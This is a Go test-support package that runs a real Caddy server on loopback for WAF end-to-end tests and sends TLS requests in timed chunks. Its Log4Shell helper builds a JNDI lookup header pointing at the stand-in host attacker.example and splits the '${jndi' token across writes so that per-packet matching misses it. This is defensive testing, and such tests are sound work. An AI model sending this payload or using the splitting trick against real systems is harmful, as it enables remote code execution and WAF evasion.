// Package caddytest runs a real Caddy binary for the ingress WAF tests
// (`-tags=waf_real_caddy`, .github/workflows/waf-caddy-e2e.yml) and talks to it
// over TLS. Test support only.
package caddytest

import (
	"bufio"
	"bytes"
	"context"
	"crypto/tls"
	"encoding/json"
	"fmt"
	"io"
	"net"
	"net/http"
	"net/http/httptest"
	"os"
	"os/exec"
	"path/filepath"
	"strconv"
	"strings"
	"sync"
	"sync/atomic"
	"testing"
	"time"
)

// Caddy is a running Caddy with an empty TLS server named srv0.
type Caddy struct {
	AdminURL string
	TLSAddr  string
	PID      int
	logs     *syncBuffer
}

// Logs is everything Caddy has written so far.
func (c *Caddy) Logs() string { return c.logs.String() }

type syncBuffer struct {
	mu  sync.Mutex
	buf bytes.Buffer
}

func (b *syncBuffer) Write(p []byte) (int, error) {
	b.mu.Lock()
	defer b.mu.Unlock()
	return b.buf.Write(p)
}

func (b *syncBuffer) String() string {
	b.mu.Lock()
	defer b.mu.Unlock()
	return b.buf.String()
}

func loopbackPort(t *testing.T) int {
	t.Helper()
	l, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		t.Fatalf("listen: %v", err)
	}
	defer func() { _ = l.Close() }()
	return l.Addr().(*net.TCPAddr).Port
}

// Start runs the binary named by the env variable, as the daemon's base config
// leaves it, with an internal issuer for hosts. A missing binary fails the
// test rather than skipping it.
func Start(t *testing.T, env string, hosts ...string) *Caddy {
	t.Helper()
	return start(t, env, "", hosts)
}

// StartOn is Start with Caddy confined to the CPUs listed in cpus (taskset's
// list format, e.g. "0-1"), from its first instruction, so that the Go runtime
// sizes itself to them.
func StartOn(t *testing.T, env, cpus string, hosts ...string) *Caddy {
	t.Helper()
	if cpus == "" {
		t.Fatal("StartOn without CPUs")
	}
	return start(t, env, cpus, hosts)
}

func start(t *testing.T, env, cpus string, hosts []string) *Caddy {
	t.Helper()
	bin := os.Getenv(env)
	if bin == "" {
		t.Fatalf("%s is not set", env)
	}
	subjects, err := json.Marshal(hosts)
	if err != nil {
		t.Fatalf("marshal hosts: %v", err)
	}
	admin, port := loopbackPort(t), loopbackPort(t)
	cfg := fmt.Sprintf(`{
  "admin": {"listen": "127.0.0.1:%d"},
  "storage": {"module": "file_system", "root": %q},
  "apps": {
    "pki": {"certificate_authorities": {"local": {"install_trust": false}}},
    "http": {"servers": {"srv0": {
      "listen": ["127.0.0.1:%d"],
      "automatic_https": {"disable_redirects": true},
      "tls_connection_policies": [{}],
      "routes": []
    }}},
    "tls": {"automation": {"policies": [{"subjects": %s, "issuers": [{"module": "internal"}]}]}}
  }
}`, admin, t.TempDir(), port, subjects)
	cfgPath := filepath.Join(t.TempDir(), "caddy.json")
	if err := os.WriteFile(cfgPath, []byte(cfg), 0o600); err != nil {
		t.Fatalf("write config: %v", err)
	}

	ctx, cancel := context.WithCancel(context.Background())
	logs := &syncBuffer{}
	args := []string{bin, "run", "--config", cfgPath}
	if cpus != "" {
		// taskset execs Caddy in its own process, so PID stays Caddy's.
		args = append([]string{"taskset", "--cpu-list", cpus}, args...)
	}
	cmd := exec.CommandContext(ctx, args[0], args[1:]...) // #nosec G204 -- a test binary named by the CI job
	home := t.TempDir()
	cmd.Env = append(os.Environ(), "HOME="+home, "XDG_DATA_HOME="+home, "XDG_CONFIG_HOME="+home)
	cmd.Stdout, cmd.Stderr = logs, logs
	if err := cmd.Start(); err != nil {
		t.Fatalf("start caddy: %v", err)
	}
	t.Cleanup(func() {
		cancel()
		_ = cmd.Wait()
		if t.Failed() {
			t.Logf("caddy output:\n%s", logs.String())
		}
	})

	c := &Caddy{
		AdminURL: fmt.Sprintf("http://127.0.0.1:%d", admin),
		TLSAddr:  fmt.Sprintf("127.0.0.1:%d", port),
		PID:      cmd.Process.Pid,
		logs:     logs,
	}
	for deadline := time.Now().Add(30 * time.Second); ; time.Sleep(100 * time.Millisecond) {
		resp, err := http.Get(c.AdminURL + "/config/") // #nosec G107 -- the loopback admin port chosen above
		if err == nil {
			resp.Body.Close()
			return c
		}
		if time.Now().After(deadline) {
			t.Fatalf("caddy admin API never came up: %v\n%s", err, logs.String())
		}
	}
}

// Send writes each chunk as its own TLS record, with a pause between them, and
// returns the response status.
func (c *Caddy) Send(t *testing.T, host string, chunks []string) int {
	t.Helper()
	var conn *tls.Conn
	for deadline := time.Now().Add(30 * time.Second); ; time.Sleep(200 * time.Millisecond) {
		var err error
		// The certificate comes from this process's own throwaway CA.
		conn, err = tls.Dial("tcp", c.TLSAddr, &tls.Config{ServerName: host, InsecureSkipVerify: true}) // #nosec G402 -- test client for a throwaway local CA
		if err == nil {
			break
		}
		if time.Now().After(deadline) {
			t.Fatalf("TLS to %s never succeeded: %v", host, err)
		}
	}
	defer func() { _ = conn.Close() }()
	_ = conn.SetDeadline(time.Now().Add(20 * time.Second))

	var writeErr error
	for i, chunk := range chunks {
		if i > 0 {
			time.Sleep(200 * time.Millisecond)
		}
		// A server may answer before it has read a large body, so a failed
		// write is only fatal when there is no response either.
		if _, writeErr = io.WriteString(conn, chunk); writeErr != nil {
			break
		}
	}
	resp, err := http.ReadResponse(bufio.NewReader(conn), nil)
	if err != nil {
		t.Fatalf("read response: %v (write: %v)", err, writeErr)
	}
	defer resp.Body.Close()
	return resp.StatusCode
}

// Expect sends chunks and checks both the status and whether the request
// reached the backend whose hits counter is given.
func (c *Caddy) Expect(t *testing.T, hits *atomic.Int64, step, host string, chunks []string, status int, reaches bool) {
	t.Helper()
	before := hits.Load()
	got := c.Send(t, host, chunks)
	reached := hits.Load() > before
	t.Logf("%s: status %d, reached backend %v", step, got, reached)
	if got != status || reached != reaches {
		t.Errorf("%s: status %d reached %v, want status %d reached %v", step, got, reached, status, reaches)
	}
}

// Backend is an upstream that answers 200 and counts the requests it gets.
func Backend(t *testing.T) (ip string, port int, hits *atomic.Int64) {
	t.Helper()
	hits = &atomic.Int64{}
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		hits.Add(1)
		if r.Header.Get("Upgrade") == "websocket" {
			w.Header().Set("Upgrade", "websocket")
			w.Header().Set("Connection", "Upgrade")
			w.WriteHeader(http.StatusSwitchingProtocols)
			return
		}
		_, _ = io.Copy(io.Discard, r.Body)
		w.Header().Set("Content-Type", "text/plain")
		_, _ = io.WriteString(w, "ok")
	}))
	t.Cleanup(srv.Close)
	addr := srv.Listener.Addr().(*net.TCPAddr)
	return addr.IP.String(), addr.Port, hits
}

// Log4Shell is a Log4Shell probe in a request header, cut inside the "${jndi"
// token so that no single write carries it: nothing that matches one packet's
// bytes can see it, and on the wire it is TLS besides.
func Log4Shell(t *testing.T, host string) []string {
	t.Helper()
	chunks := []string{
		"GET / HTTP/1.1\r\nHost: " + host + "\r\nUser-Agent: waf-e2e\r\nAccept: */*\r\nX-Api-Version: ${jn",
		"di:ldap://attacker.example/a}\r\nConnection: close\r\n\r\n",
	}
	for _, chunk := range chunks {
		if strings.Contains(chunk, "${jndi") {
			t.Fatalf("the probe is not split: %q", chunk)
		}
	}
	return chunks
}

// Request is one ordinary request, with a body when contentType is set.
func Request(host, method, contentType, body string) []string {
	head := method + " / HTTP/1.1\r\nHost: " + host + "\r\nUser-Agent: waf-e2e\r\nAccept: */*\r\nConnection: close\r\n"
	if contentType != "" {
		head += "Content-Type: " + contentType + "\r\nContent-Length: " + strconv.Itoa(len(body)) + "\r\n"
	}
	return []string{head + "\r\n" + body}
}
